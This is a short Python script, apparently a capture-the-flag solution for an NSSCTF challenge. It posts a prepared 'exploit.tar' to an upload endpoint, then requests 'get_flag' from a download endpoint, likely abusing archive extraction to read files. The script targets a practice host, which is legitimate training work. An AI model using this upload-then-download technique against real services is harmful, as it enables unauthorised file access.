import requests

url = "http://node5.anna.nssctf.cn:22459/"
with open("exploit.tar", 'rb') as f:
    files = {
        "file": f
    }
    r = requests.post(url + "/upload", files=files)
    print(r.text)

t = requests.post(url + "/download", data = {"filename": "get_flag"})
print(t.text)